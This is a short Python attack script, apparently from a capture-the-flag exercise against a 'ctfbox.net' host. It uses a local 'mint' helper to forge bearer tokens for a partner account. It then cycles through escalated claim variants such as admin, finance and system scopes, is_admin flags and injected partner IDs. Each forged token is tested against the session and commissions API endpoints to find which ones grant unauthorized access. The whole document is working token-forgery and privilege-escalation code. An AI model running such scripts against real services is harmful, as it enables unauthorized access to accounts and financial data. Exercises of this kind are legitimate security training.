import sys, json; sys.path.insert(0,"/tmp/argus_ctf_ferrymoor")
from mint import mint
import urllib.request, urllib.error
BASE="https://55ff1f81eab49bd68d17.ctfbox.net"
V="PA-3RYPFXUC"
def call(path, tok):
    r=urllib.request.Request(BASE+path, headers={"Authorization":"Bearer "+tok,"Accept":"application/json"})
    try:
        with urllib.request.urlopen(r,timeout=15) as resp: return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e: return e.code, e.read().decode()
    except Exception as e: return "ERR", str(e)[:100]
scopes=["partner","finance","admin","internal","worker","settlement","staff","operator","system"]
variants=[{"scope":s} for s in scopes]
variants += [
 {"scope":"partner","role":"finance"},{"scope":"partner","role":"admin"},{"scope":"partner","admin":True},
 {"scope":"partner","is_admin":True},{"scope":"partner","partner":"PA-3RYPFXUC"},
 {"scope":"partner","partner_id":"PA-3RYPFXUC"},{"scope":"partner","finance":True},
 {"scope":"finance","role":"finance"},{"scope":"admin","admin":True},
 {"scope":"partner","scopes":["partner","finance"]},
]
for v in variants:
    tok=mint(V, extra=v)
    s1,r1=call("/api/partner/v1/session", tok)
    s2,r2=call("/api/partner/v1/commissions?partner="+V, tok)
    print(v, "| session", s1, "| comm", s2, "list_ref" in r2, r2[:130])
